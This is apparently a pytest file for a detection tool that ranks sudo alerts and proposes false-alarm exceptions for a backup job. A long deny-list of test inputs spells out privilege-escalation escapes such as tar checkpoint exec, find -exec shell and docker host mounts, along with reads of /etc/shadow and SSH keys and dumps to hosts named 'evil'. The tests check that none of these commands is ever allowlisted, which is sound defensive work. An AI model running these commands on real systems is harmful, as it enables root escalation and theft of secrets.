"""PRT3 (#1308): the gate that sorts — its order, the exceptions it proposes after three false alarms, and the
detections they set aside, said (glorfindel/gate_exceptions.py, glorfindel/decision_queue.py).

The order: the gravity first, always; then the VM's level (`essential` first, PRI1 — the operator's, never the
model's); then the new before the already handled (an incident open on the VM for the same technique); then the
arrival — and the order never admits beyond the room of PRT1. The exceptions (decisions of Jonathan, 29/11): one
proposed after three « False alarm » verdicts on one VM, one rule, one motif — never two; accepted or refused on
its card; seven days; broken by itself on a grave technique, a different motif or a jump of volume, said; never
a grave technique; written in the watch's state; an unreadable state sets nothing aside; two processes keep the
count. And the first real case: the scheduled backup of a bench VM.

Every identifier is made up (repository public): documentation addresses (RFC 5737), 00000000-… GUIDs, example
names. No Azure, no model: `respond` is a fake, the graph behind it reached through it alone.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import textwrap
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest

from glorfindel import decision_queue as dq
from glorfindel import escalations
from glorfindel import gate_exceptions as gx
from glorfindel.decision_queue import DecisionGate, decide_or_card

SUB = "00000000-0000-0000-0000-0000000000cc"
NIGHT = 86400.0
VM = f"/subscriptions/{SUB}/resourcegroups/rg-example/providers/microsoft.compute/virtualmachines/vm-example-01"


def _vm(name: str = "vm-example-01") -> str:
    return f"/subscriptions/{SUB}/resourceGroups/rg-example/providers/Microsoft.Compute/virtualMachines/{name}"


def _det(rule: str = "sudo-privilege-escalation", ttp: str = "T1548.003", *, vm: str | None = None,
         severity: str = "high", row: dict | None = None, sid: str = "1", event: str = "detection") -> dict:
    """A detection as the RulePoller dispatches it."""
    return {"signal_id": f"rule-{rule}-{abs(hash((rule, sid))) % 10**8:08x}", "event": event, "ttp": ttp,
            "severity": severity, "resource_id": vm or _vm(), "resource_type": "vm", "provider": "azure",
            "timestamp": f"2026-11-27T02:00:0{sid[-1]}+00:00",
            "context": {"rule_name": rule, "run_id": f"watch-{rule}-20261127T020000Z", "asset_name": "vm-example-01",
                        "attribution": "asset"},
            "raw_signal": {"detection_source": "azure_monitor", "first_result_row": row or {}}}


def _sudo(command: str = "/usr/bin/tar czf /var/backups/vm-example-01-20261127.tgz /srv/data",
          account: str = "backup", **kw) -> dict:
    """The bench VM's scheduled backup (cron, 02:00): sudo's line, as the shipped rule reads it."""
    msg = f"{account} : PWD=/var/backups ; USER=root ; COMMAND={command}"      # Debian's « backup »: its home
    return _det(row={"Computer": "vm-example-01", "ProcessName": "sudo", "SyslogMessage": msg}, **kw)


def _line(fields: str, command: str = "/usr/bin/tar czf /var/backups/vm-example-01-20261127.tgz /srv/data",
          account: str = "backup", **kw) -> dict:
    """A sudo line of the shipped rule, with its fields before COMMAND= as given."""
    return _det(row={"Computer": "vm-example-01", "ProcessName": "sudo",
                     "SyslogMessage": f"{account} : {fields}COMMAND={command}"}, **kw)


def _ransomware(**kw) -> dict:
    return _det("ransomware-disk-write", "T1486", row={"Computer": "vm-example-01", "MaxWrite": 80.0}, **kw)


class _Clock:
    def __init__(self) -> None:
        self.t = 1000.0

    def __call__(self) -> float:
        return self.t


class _Graph:
    """The graph: a card for a human, as `escalate_to_human` writes it — the model behind it, counted here."""

    def __init__(self) -> None:
        self.seen: list[dict] = []

    def __call__(self, data: dict) -> dict:
        self.seen.append(data)
        escalations.record(signal_id=data["signal_id"], resource_id=data["resource_id"], action="",
                           escalation_type="low_confidence", reason="the model is unsure: a card for a human",
                           rule_name=data["context"]["rule_name"], ttp=data["ttp"], severity=data["severity"],
                           source="real")
        return {"signal": data, "escalate": True, "decision_model": "example/model"}


def _cards(kind: str | None = None) -> list[dict]:
    return [e for e in escalations.all_escalations() if kind is None or e.get("escalation_type") == kind]


def _false_alarm(card_id: str) -> None:
    """The operator in TO JUDGE: « wrong · false alarm », the card acknowledged."""
    escalations.set_verdict(card_id, "wrong", cause="false_alarm")
    escalations.resolve(card_id)


def _night(gate, clock, graph, n: int, **kw) -> tuple:
    """Night n: the backup's archive named by its own date (2026-11-1n), as the cron writes it."""
    clock.t += NIGHT
    kw.setdefault("command", f"/usr/bin/tar czf /var/backups/vm-example-01-202611{10 + n:02d}.tgz /srv/data")
    return decide_or_card(_sudo(sid=str(n), **kw), graph, gate)


def _three_false_alarms(gate, clock, graph, start: int = 1) -> None:
    for n in range(start, start + 3):
        state, _why, _wait = _night(gate, clock, graph, n)
        assert state is not None
        _false_alarm(_cards("low_confidence")[-1]["id"])


def _accepted(now=None) -> str:
    gx.refresh(now=now)
    card = _cards(gx.PROPOSAL_TYPE)[-1]
    escalations.answer_exception(card["id"], True)
    gx.refresh(now=now)
    (key,) = json.loads(gx.STORE.read_text())["exceptions"]
    return key


# ── the order of the gate ─────────────────────────────────────────────────────────────────────────

class _Autonomy:
    def __init__(self, essential=()) -> None:
        self.essential = set(essential)

    def level_of(self, name: str) -> str:
        return "essential" if name in self.essential else "standard"


class _Incidents:
    def __init__(self, ttps: dict) -> None:
        self.ttps = ttps

    def get_active(self, resource_id: str):
        t = self.ttps.get(resource_id)
        return SimpleNamespace(ttps=t, confirmed=[], confirmed_at={}) if t is not None else None


def test_order_of_reads_the_level_and_the_already_handled_never_the_model():
    autonomy = _Autonomy({"vm-db-prod"})
    assert dq.order_of(_ransomware(vm=_vm("vm-db-prod")), autonomy=autonomy) == (0, 0)
    assert dq.order_of(_ransomware(vm=_vm("vm-web-01")), autonomy=autonomy) == (1, 0)
    handled = _Incidents({_vm("vm-web-01"): ["T1486"], _vm("vm-dev-01"): ["T1110.001"]})
    assert dq.order_of(_ransomware(vm=_vm("vm-web-01")), handled, autonomy) == (1, 1)
    assert dq.order_of(_ransomware(vm=_vm("vm-dev-01")), handled, autonomy) == (1, 0)    # another technique
    # What cannot be read ranks first, never later: a config that raises, an incident registry that raises.
    broken = SimpleNamespace(level_of=lambda name: 1 / 0)
    assert dq.order_of(_ransomware(), SimpleNamespace(get_active=lambda rid: 1 / 0), broken) == (0, 0)


def _full_gate():
    """A gate whose room of the grave ones takes one decision (per_min 2, low 1), filled for the minute."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock, per_min=2, low_per_min=1)
    for i in "ab":
        state, _w, _s = decide_or_card(_det(f"rule-{i}", "T1486", vm=_vm(f"vm-fill-{i}"), row={"x": i}), graph, gate)
        assert state is not None
    return clock, graph, gate


def _ordered(monkeypatch, essential=(), handled=None):
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config",
                        lambda *a, **k: SimpleNamespace(autonomy=_Autonomy(essential)))
    return _Incidents(handled or {})


def _retry(data, graph, gate, incidents=None):
    state, why, wait_s = decide_or_card(data, graph, gate, incidents=incidents)
    return "decided" if state is not None else ("order" if why.startswith("ranked behind") else "wait")


def test_the_level_ranks_the_grave_ones_that_wait_essential_first(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    standard, essential = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-db-prod"))
    assert _retry(standard, graph, gate, incidents) == "wait"        # told first
    assert _retry(essential, graph, gate, incidents) == "wait"
    clock.t += 61                                                     # the room is back
    assert _retry(standard, graph, gate, incidents) == "order"       # it retries first: behind the essential one
    assert _retry(essential, graph, gate, incidents) == "decided"
    assert _retry(standard, graph, gate, incidents) in ("decided", "wait")
    assert [d["resource_id"] for d in graph.seen[2:3]] == [_vm("vm-db-prod")]


def test_the_gravity_first_always_a_compromise_on_a_standard_vm_before_a_grave_one_on_an_essential(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    grave_essential = _ransomware(vm=_vm("vm-db-prod"))
    compromise = _det("ssh-brute-force", "T1110.001", vm=_vm("vm-web-01"), severity="critical",
                      row={"SourceIP": "203.0.113.7", "Correlation": "ssh-login-after-brute-force"})
    assert dq.gravity(compromise) == dq.CRITICAL
    assert _retry(grave_essential, graph, gate, incidents) == "wait"
    assert _retry(compromise, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(grave_essential, graph, gate, incidents) == "order"    # the level never passes the gravity
    assert _retry(compromise, graph, gate, incidents) == "decided"


def test_the_new_before_the_already_handled_at_equal_level(monkeypatch):
    incidents = _ordered(monkeypatch, handled={_vm("vm-web-01"): ["T1486"]})
    clock, graph, gate = _full_gate()
    handled, new = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-web-02"))
    assert _retry(handled, graph, gate, incidents) == "wait"
    assert _retry(new, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(handled, graph, gate, incidents) == "order"
    assert _retry(new, graph, gate, incidents) == "decided"


def test_then_the_arrival_at_equal_rank(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    first, second = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-web-02"))
    assert _retry(first, graph, gate, incidents) == "wait"
    assert _retry(second, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(second, graph, gate, incidents) == "order"              # equal rank: the first told passes
    assert _retry(first, graph, gate, incidents) == "decided"


def test_after_a_long_wait_only_the_gravity_and_the_arrival_rank_it_none_starves():
    """ORDER_AGE_S: a standard one that waited that long, retrying, is no longer held behind a newer essential one."""
    clock = _Clock()
    gate = DecisionGate(clock=clock, per_min=1, low_per_min=0)
    fill = _ransomware(vm=_vm("vm-fill"))
    kind, _why, ticket = gate.admit(fill, order=(1, 0))
    assert kind == "" and ticket                       # in flight: the room taken
    old, newer = _ransomware(vm=_vm("vm-web-03")), _ransomware(vm=_vm("vm-db-prod"))
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    while clock.t < 1000 + dq.ORDER_AGE_S:
        clock.t += dq.IN_FLIGHT_RECHECK_S
        assert gate.admit(old, order=(1, 0))[0] == "wait"
    assert gate.admit(newer, order=(0, 0))[0] == "wait"
    gate.spent(fill, {"signal": fill}, ticket)         # its reserve given back, no call made
    assert gate.admit(newer, order=(0, 0))[0] == "order"
    assert gate.admit(old, order=(1, 0))[0] == ""


def test_a_waiting_one_that_never_comes_back_holds_no_other_and_the_order_never_passes_the_room(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    gone, other = _ransomware(vm=_vm("vm-db-prod")), _ransomware(vm=_vm("vm-web-01"))
    assert _retry(gone, graph, gate, incidents) == "wait"
    assert _retry(other, graph, gate, incidents) == "wait"
    clock.t += 61 + dq.ORDER_STALE_S + 1                                   # the essential one left its queue
    assert _retry(other, graph, gate, incidents) == "decided"
    # The room of PRT1 holds: two graves a minute here, never three, whatever the order.
    for i in range(3):
        _retry(_ransomware(vm=_vm(f"vm-web-1{i}")), graph, gate, incidents)
    assert len(graph.seen) <= 2 + 2


def test_a_low_detection_is_never_ranked_it_never_waits(monkeypatch):
    incidents = _ordered(monkeypatch)
    clock, graph, gate = _full_gate()
    assert _retry(_ransomware(vm=_vm("vm-web-01")), graph, gate, incidents) == "wait"
    clock.t += 61
    state, why, wait_s = decide_or_card(_sudo(vm=_vm("vm-web-02")), graph, gate, incidents=incidents)
    assert state is not None and wait_s == 0          # the low class's room: no grave one ranks it


# ── the motif ─────────────────────────────────────────────────────────────────────────────────────

def test_the_motif_is_the_line_exactly_only_a_date_in_a_files_name_may_change():
    m = gx.motif_of(_sudo())
    assert m == {"rule": "sudo-privilege-escalation", "account": "backup", "how": "PWD=/var/backups ; USER=root",
                 "command": "/usr/bin/tar czf /var/backups/vm-example-01-<date>.tgz /srv/data"}
    for other_night in ("vm-example-01-20261128.tgz", "vm-example-01-2026-11-28.tgz"):
        dated = gx.motif_of(_sudo(f"/usr/bin/tar czf /var/backups/{other_night} /srv/data"))
        assert dated["command"].endswith("vm-example-01-<date>.tgz /srv/data")
    assert gx.motif_of(_sudo("/usr/bin/tar czf /var/backups/vm-example-01-202611280230.tgz /srv/data"))["command"] \
        == "/usr/bin/tar czf /var/backups/vm-example-01-<date>.tgz /srv/data"
    assert gx.motif_of(_sudo("/usr/bin/tar czf /var/backups/vm-example-02-20261128.tgz /srv/data")) != m
    assert gx.motif_of(_sudo(account="admin")) != m


@pytest.mark.parametrize("name", [
    "dump-1234.tgz",              # a number
    "dump-12345678.tgz",          # eight digits, no date
    "dump-20261340.tgz",          # a month 13
    "dump-20260230.tgz",          # 30 February
    "dump-202611272560.tgz",      # 25:60
    "dump-2026-1127.tgz",         # half a dash form
])
def test_a_number_that_is_no_date_is_never_normalized(name):
    """Only a valid date may change (Jonathan, 30/11); a number, a size, a counter stays as it is."""
    m = gx.motif_of(_sudo(f"/usr/bin/tar czf /var/backups/{name} /srv/data"))
    assert m is not None and "<date>" not in m["command"]
    other = name.replace("2026", "2027").replace("1234", "1235").replace("5678", "5679")
    assert gx.motif_of(_sudo(f"/usr/bin/tar czf /var/backups/{other} /srv/data")) != m


@pytest.mark.parametrize("one,other", [
    ("/usr/bin/rsync -a /srv/ backup@10.0.0.5:/backups/b", "/usr/bin/rsync -a /srv/ backup@203.0.113.66:/backups/b"),
    ("/usr/bin/cp /srv/x /srv/backup/10.0.0.5", "/usr/bin/cp /srv/x /srv/backup/203.0.113.66"),
    ("/usr/bin/tar czf /var/backups/2026/x.tgz /srv", "/usr/bin/tar czf /var/backups/2027/x.tgz /srv"),   # a directory
    ("/usr/bin/du -s /srv/a", "/usr/bin/du -h /srv/a"),
    ("/usr/bin/xz -T2 /var/backups/a.tar", "/usr/bin/xz -T8 /var/backups/a.tar"),
])
def test_what_is_admitted_is_kept_to_the_character(one, other):
    a, b = gx.motif_of(_sudo(one)), gx.motif_of(_sudo(other))
    assert a is not None and b is not None and a != b


# The reviewer's probes (tour 3) and more: none of them ever has a motif — a card each time.
CRON = "PWD=/srv ; USER=root ; "
TTY = "TTY=pts/0 ; PWD=/srv ; USER=root ; "
NEVER = [
    (CRON, "/usr/bin/setarch x86_64 /bin/bash"), (CRON, "/usr/bin/valgrind /bin/bash"),
    (CRON, "/usr/bin/perf stat /bin/bash"), (CRON, "/usr/bin/setpriv --reuid=0 /bin/bash"),
    (CRON, "/usr/bin/python3 -i /opt/jobs/check.py"), (CRON, "/usr/bin/python3 -m code"),
    (CRON, "/usr/bin/python3 /opt/jobs/report-20261127.py"), (CRON, "/usr/bin/perl -d /opt/jobs/check.pl"),
    (CRON, "/usr/bin/irb"), (CRON, "/usr/bin/node -i"), (TTY, "/usr/bin/systemctl status nginx"),
    (TTY, "/usr/bin/journalctl -u nginx"), (TTY, "/usr/bin/git log"), (CRON, "/usr/bin/git -C /srv/app log"),
    (TTY, "/usr/bin/mysql"), (TTY, "/usr/bin/sqlite3 /srv/db"), (CRON, "/usr/bin/expect -f /opt/x.exp"),
    (CRON, "/home/admin/bin/nightly.sh"), ("PWD=/tmp ; USER=root ; ", "./backup.sh"), (CRON, "./backup.sh"),
    (CRON, "/var/lock/backup.sh"), (CRON, "/run/lock/backup.sh"), (CRON, "/var/crash/job.sh"),
    (CRON, "/usr/tmp/job.sh"), (CRON, "/var/run/user/1000/job"), (CRON, "/./tmp/job.sh"), (CRON, "../../tmp/job.sh"),
    (CRON, "/usr/bin/tar xzf /home/admin/inbox/release-20261127.tgz -C /srv/app"),
    (CRON, "/usr/bin/dpkg -i /srv/pkgs/agent-1.2.3.deb"), (CRON, "/usr/bin/cp /home/admin/build/tool /usr/local/bin/tool"),
    (CRON, "/usr/bin/tar -xf /srv/a.tar --to-command=/bin/sh"), (CRON, "/usr/bin/rsync -e /srv/x.sh /srv a:/b"), (CRON, "/usr/bin/rsync -e /srv/x.sh /srv a:/srv/b"),
    (CRON, "/usr/bin/rsync --rsh=/srv/x.sh /srv a:/b"), (CRON, "/usr/bin/rsync --rsync-path=/srv/x /srv a:/b"),
    (CRON, "/usr/bin/tar -cf /var/backups/a-1.tar --use-compress-program=/srv/x.sh /srv"),
    (CRON, "/usr/bin/tar -I /srv/z.sh -cf /var/backups/a-20261127.tar /srv"),
    (CRON, "/usr/bin/tar -cf /var/backups/a.tar -F /srv/x.sh /srv"),
    (CRON, "/usr/bin/tar -cf /var/backups/a.tar --checkpoint-action=exec=/srv/x /srv"),
    (CRON, "/usr/bin/find /srv -name x -exec /bin/sh"), (CRON, "/usr/bin/find /srv -delete"),
    (CRON, "/usr/bin/find /srv -execdir /srv/x"),
    (CRON, "/usr/bin/zip /var/backups/a-1.zip /srv -T -TT /srv/x.sh"), (CRON, "/usr/sbin/logrotate -f /srv/rot.conf"),
    (CRON, "/usr/bin/docker run --rm -v /:/host alpine chroot /host"), (CRON, "/usr/bin/ssh -o ProxyCommand=/srv/x x"),
    (CRON, "/usr/bin/make -C /srv/proj"), (CRON, "/bin/bash"), (CRON, "/usr/bin/vim.basic /srv/notes"),
    (CRON, "/usr/bin/vim.tiny /srv/notes"), (CRON, "/usr/bin/editor /srv/notes"), (CRON, "/usr/bin/pager /var/log/x"),
    (CRON, "/usr/bin/ed /srv/notes"), (CRON, "/usr/bin/emacs /srv/notes"), (CRON, "/usr/bin/most /var/log/x"),
    (CRON, "/usr/bin/w3m /srv/x.html"), (CRON, "/usr/bin/scp -S /srv/x.sh a b"), (CRON, "/usr/bin/sqlite3 /srv/db .shell"),
    (CRON, "/usr/bin/openssl req -engine /srv/x.so"), (CRON, "/usr/bin/apt-get update -o APT::Update::Pre-Invoke::=/srv/x"),
    (CRON, "/usr/sbin/service ../../srv/x.sh"), (CRON, "/usr/bin/run-parts /srv/parts"),
    (CRON, "/usr/bin/flock /srv/x /bin/bash"), (CRON, "/usr/bin/time /bin/bash"), (CRON, "/usr/bin/ionice -c3 /bin/bash"),
    (CRON, "/usr/bin/env -S bash"), (CRON, "/usr/local/bin/tar czf /var/backups/a.tgz /srv"),
    (CRON, "/usr/bin/../bin/tar czf /var/backups/a.tgz /srv"), (CRON, "//usr/bin/tar czf /var/backups/a.tgz /srv"),
    (CRON, "/usr/bin/tar czf /var/backups/a.tgz /srv --unknown-option"), (CRON, "/usr/bin/tar czf /var/backups/a.tgz data"),
    (CRON, "/usr/bin/tar czf /var/backups/a.tgz /srv/../home/admin"), (CRON, "/usr/bin/mkdir -m 4755 /srv/x"),
    (CRON, "/usr/bin/cat /etc/shadow"), (CRON, "/usr/bin/cp /srv/job /etc/cron.d/job"),
    (CRON, "/usr/bin/cat /dev/sda1"), (CRON, "/usr/bin/cat /proc/self/environ"),
    (CRON, "/usr/bin/tar czf /tmp/a.tgz /srv"), (CRON, "/usr/bin/tar czf /root/a.tgz /srv"),
    (CRON, "/usr/bin/echo x >&1"), (CRON, "/usr/bin/cat /srv/a;id"),
    ("TTY=pts/0 ; PWD=/var/backups ; USER=root ; ", "/usr/bin/tar czf /var/backups/vm-01-20261127.tgz /srv"),
    ("PWD=/home/backup ; USER=root ; ", "/usr/bin/tar czf /var/backups/vm-01-20261127.tgz /srv"),
    ("PWD=/var/tmp ; USER=root ; ", "/usr/bin/tar czf /var/backups/vm-01-20261127.tgz /srv"),
    ("PWD=/srv/work  ; USER=root ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),        # a value that ends blank
    ("PWD=/srv/work; ; USER=root ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),       # « ; » in a value
    ("PWD=/srv ; ENV=PATH=/srv/bin ; USER=root ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),
    ("USER=root ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),                       # no PWD
    # The fourth review: sudo's other fields, rsync's remote paths, an option's value, the system's trees.
    ("TTY=unknown ; PWD=/var/backups ; USER=root ; CHROOT=/tmp/jail ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),
    ("PWD=/var/backups ; USER=root ; CHROOT=/home/backup/jail ; ", "/usr/bin/cat /srv/x"),
    ("PWD=/var/backups ; USER=root ; CWD=/tmp ; ", "/usr/bin/tar czf /var/backups/a.tgz /srv"),
    ("TTY=unknown ; PWD=/srv ; CWD=/home/admin ; USER=root ; ", "/usr/bin/tar -xf release.tar -C /usr/local/bin"),
    ("PWD=/var/backups ; USER=root ; TSID=000001 ; ", "/usr/bin/cat /srv/x"),
    ("PWD=/var/backups ; USER=#0 ; ", "/usr/bin/cat /srv/x"),
    ("PWD=/var/backups ; USER=root ; GROUP=1disk ; ", "/usr/bin/cat /srv/x"),
    (CRON, "/usr/bin/rsync -a localhost:/tmp/payload /srv/tool"), (CRON, "/usr/bin/rsync -a localhost:/home/admin/x /srv/x"),
    (CRON, "/usr/bin/rsync -a localhost:/root/.ssh /srv/www/"), (CRON, "/usr/bin/rsync -a localhost: /srv/www/"),
    (CRON, "/usr/bin/rsync -a /srv -- -Fx:/"), (CRON, "/usr/bin/rsync -a -- /srv -x:"),
    (CRON, "/usr/bin/rsync -a admin@localhost:/home/admin/build/tool /srv/tool"),
    (CRON, "/usr/bin/tar czf backup@203.0.113.9:x.tgz /srv"), (CRON, "/usr/bin/tar --file=evil:x -cz /srv"),
    (CRON, "/usr/bin/tar -x --file=admin@localhost:tool.tar -C /srv"), (CRON, "/usr/bin/tar -xf /srv/a.tar -f -Fcfg:x"),
    (CRON, "/usr/bin/tar -czf evil:x /srv"), (CRON, "/usr/bin/tar cf - /srv"), (CRON, "/usr/bin/tar -xf /srv/x.tar -C etc"),
    (CRON, "/usr/bin/pg_dump -f x.sql app"), (CRON, "/usr/bin/mysqldump -r x.sql -h evil app"),
    (CRON, "/usr/bin/pg_dump --dbname=host=evil sslmode=disable"), (CRON, "/usr/bin/find /srv -newer -exec -print"),
    (CRON, "/usr/bin/mysqldump --host=db@evil app"), (CRON, "/usr/bin/mysqldump --host=evil:3306 app"),
    (CRON, "/usr/bin/pg_dump -d host=evil app"), (CRON, "/usr/bin/pg_dump -U -c app"),
    (CRON, "/usr/bin/mysqldump -u -h app"),
    (CRON, "/usr/bin/cat /etc/ssh/ssh_host_ed25519_key"), (CRON, "/usr/bin/cat /etc/ssl/private/server.key"),
    (CRON, "/usr/bin/cat /var/lib/waagent/ovf-env.xml"), (CRON, "/usr/bin/cp /srv/x /usr/local/bin/x"),
    (CRON, "/usr/bin/cp -t /srv/www /etc/ssh/ssh_host_rsa_key"), (CRON, "/usr/bin/tar xzf /srv/in/a.tgz -C /etc"),
    (CRON, "/usr/bin/cp -a /srv/x /var/spool/cron/crontabs/root"), (CRON, "/usr/bin/cp /srv/x /boot/grub/grub.cfg"),
    (CRON, "/usr/bin/cat /var/mail/root"), (CRON, "/usr/bin/tar -xzf /srv/x.tgz -C /"),
    # journalctl: its narrow form only, each value at its floor (PRT3c, Jonathan 30/11); anything else, a card
    (CRON, "/usr/bin/journalctl"), (CRON, "/usr/bin/journalctl --rotate"), (CRON, "/usr/bin/journalctl --rotate --vacuum-time=1s"),
    (CRON, "/usr/bin/journalctl --vacuum-time=1s"), (CRON, "/usr/bin/journalctl --vacuum-time=14"),
    (CRON, "/usr/bin/journalctl --vacuum-time=23h"), (CRON, "/usr/bin/journalctl --vacuum-time=14dd"),
    (CRON, "/usr/bin/journalctl --vacuum-time=+14d"), (CRON, "/usr/bin/journalctl --vacuum-time=14D"),
    (CRON, "/usr/bin/journalctl --vacuum-size=1K"), (CRON, "/usr/bin/journalctl --vacuum-size=9M"),
    (CRON, "/usr/bin/journalctl --vacuum-size=500"), (CRON, "/usr/bin/journalctl --vacuum-size=10m"),
    (CRON, "/usr/bin/journalctl --vacuum-files=1"), (CRON, "/usr/bin/journalctl --vacuum-files=0"),
    (CRON, "/usr/bin/journalctl --vacuum-files="), (CRON, "/usr/bin/journalctl --vacuum-time=14d --vacuum-time=14d"),
    (CRON, "/usr/bin/journalctl --rotate --rotate --vacuum-time=14d"), (CRON, "/usr/bin/journalctl --rotate=1 --vacuum-time=14d"),
    (CRON, "/usr/bin/journalctl -D /srv/j --vacuum-time=14d"), (CRON, "/usr/bin/journalctl -M x --vacuum-time=14d"),
    (CRON, "/usr/bin/journalctl --root=/srv --vacuum-time=14d"), (CRON, "/usr/bin/journalctl --image=/srv/x.img --vacuum-time=14d"),
    (CRON, "/usr/bin/journalctl --vacuum-time=14d --flush"), (CRON, "/usr/bin/journalctl --vacuum-time=14d -q"),
    (CRON, "/usr/sbin/journalctl --vacuum-time=14d"), (CRON, "/sbin/journalctl --vacuum-time=14d"),
    (CRON, "/usr/local/bin/journalctl --vacuum-time=14d"), (CRON, "/srv/journalctl --vacuum-time=14d"),
    (CRON, "/usr/bin/journalctl  --vacuum-time=14d"),
    # /usr's aliases on a merged /usr, and what runs as root later (review of PRT3, tour 5)
    (CRON, "/usr/bin/cp /srv/x /bin/tar"), (CRON, "/usr/bin/cp /srv/x /sbin/sshd"), (CRON, "/usr/bin/cp -t /bin /srv/x"),
    (CRON, "/usr/bin/cp /srv/x /lib/udev/rules.d/99-x.rules"), (CRON, "/usr/bin/cp /srv/x /lib/tmpfiles.d/x.conf"),
    (CRON, "/usr/bin/cp /srv/x /lib/x86_64-linux-gnu/libpam.so.0"), (CRON, "/usr/bin/cp /srv/x /lib64/ld-linux.so.2"),
    (CRON, "/usr/bin/cp /srv/x /var/lib/dpkg/info/openssh-server.postinst"),
    (CRON, "/usr/bin/cp /srv/x /var/lib/polkit-1/localauthority/x.pkla"), (CRON, "/usr/bin/cp /srv/empty /var/log/auth.log"),
    # The parent of a tree refused, and anything off the roots (review of PRT3, tour 6): a card
    (CRON, "/usr/bin/cp -r /srv/release/dpkg /var/lib"), (CRON, "/usr/bin/rsync -a /srv/release/spool /var/"),
    (CRON, "/usr/bin/tar -xf /srv/in/release.tar -C /var"), (CRON, "/usr/bin/tar czf /srv/www/v.tgz /var/lib"),
    (CRON, "/usr/bin/cp /srv/release/x /var/lib/cloud/scripts/per-boot/x"), (CRON, "/usr/bin/cp /srv/x /opt/app/bin/run"),
    (CRON, "/usr/bin/cp /srv/x /var/www/html/x.php"), (CRON, "/usr/bin/cp /srv/x /var/lib/docker/x"),
    (CRON, "/usr/bin/cat /var/lib/sss/db/cache.ldb"), (CRON, "/usr/bin/du -sh /var"), (CRON, "/usr/bin/cp -a /srv/etc /"),
    (CRON, "/usr/bin/rsync -a /var/lib /srv/www/"), (CRON, "/usr/bin/cp -a /var /srv/www/v"),
    (CRON, "/usr/bin/cp /srv/x /srvx/y"), (CRON, "/usr/bin/cp /srv/x /mntfoo/y"), (CRON, "/usr/bin/cp /srv/x /var/backupsx"),
    (CRON, "/usr/bin/rsync -a /srv/x backup@10.0.0.5:/b"), (CRON, "/usr/bin/cp /srv/x /var/lib/snapd/x"),
    ("PWD=/var ; USER=root ; ", "/usr/bin/cat /srv/x"), ("PWD=/opt/app ; USER=root ; ", "/usr/bin/cat /srv/x"),
    (CRON, "/usr/bin/journalctl -u nginx"), (CRON, "/usr/bin/journalctl --vacuum-time=14d --file=/srv/x"),
    (CRON, "/usr/bin/journalctl --directory=/srv/j --vacuum-time=14d"), (CRON, "/usr/bin/journalctl --vacuum-time=14 days"),
    (CRON, "/usr/bin/journalctl --vacuum-time=-1"), (CRON, "/usr/bin/journalctl --vacuum-size=500X"),
    (CRON, "/usr/bin/journalctl --vacuum-files=3x"), (CRON, "/usr/bin/journalctl --vacuum-time=14d /srv"),
    (CRON, "/usr/bin/journalctl --vacuum-time 14d"), (TTY, "/usr/bin/journalctl --vacuum-time=14d"),
]


@pytest.mark.parametrize("fields,command", NEVER)
def test_never_a_motif_outside_the_allowlist(fields, command):
    assert gx.motif_of(_line(fields, command, account="admin")) is None


def test_the_allowlist_admits_the_bench_jobs_shapes():
    for command in ("/usr/bin/tar czf /var/backups/vm-01-20261127.tgz /srv/data",
                    "/bin/tar -czf /var/backups/a.tgz --exclude=*.tmp /srv",
                    "/usr/bin/tar --create --gzip --file=/var/backups/a.tgz /srv",
                    "/usr/bin/rsync -az --delete /srv/ backup@10.0.0.5:/backups/b/",
                    "/usr/bin/find /var/backups -name *.tgz -mtime +7 -print",
                    "/usr/bin/gzip -9 /var/backups/a.tar", "/usr/bin/pg_dump -U postgres -Fc -f /var/backups/db.dump db",
                    "/usr/bin/mysqldump --single-transaction --all-databases --result-file=/var/backups/db.sql",
                    "/usr/bin/rsync -a /srv backup@203.0.113.9:/data/vol/", "/usr/bin/xz -T0 /var/backups/a.tar",
                    "/bin/tar czf /var/backups/a.tgz /srv", "/usr/bin/cat /srv/x"):
        assert gx.motif_of(_line("PWD=/var/backups ; USER=root ; ", command)) is not None, command
    from glorfindel.gate_allowlist import PROGRAMS
    assert all(spec.why for spec in PROGRAMS.values())


@pytest.mark.parametrize("fields", [
    "PWD=/var/backups\u00a0 ; USER=root ; ", "PWD=/var/back\tups ; USER=root ; ",
    "PWD=/var/backups ; USER=root ; GROUP=di\u00a0sk ; ", "PWD=/var/backups ; USER=root ; GROUP=di\tsk ; ",
])
def test_a_field_with_a_blank_that_is_no_space_or_out_of_ascii_has_no_motif(fields):
    assert gx.motif_of(_line(fields)) is None


def test_sudo_keeps_every_field_before_the_command_tty_unknown_is_none():
    cron = gx.motif_of(_sudo())
    assert gx.motif_of(_line("TTY=unknown ; PWD=/var/backups ; USER=root ; ")) == cron
    assert gx.motif_of(_line("TTY=pts/0 ; PWD=/var/backups ; USER=root ; ")) is None      # a terminal: never a motif
    assert gx.motif_of(_line("PWD=/var/backups USER=root ")) == cron                  # as the agent writes it
    as_postgres = gx.motif_of(_line("PWD=/var/backups ; USER=postgres ; "))
    group = gx.motif_of(_line("PWD=/var/backups ; USER=root ; GROUP=disk ; "))
    elsewhere = gx.motif_of(_line("PWD=/srv ; USER=root ; "))
    assert as_postgres["how"] == "PWD=/var/backups ; USER=postgres" and as_postgres != cron
    assert group["how"].endswith("GROUP=disk") and group != cron and elsewhere != cron
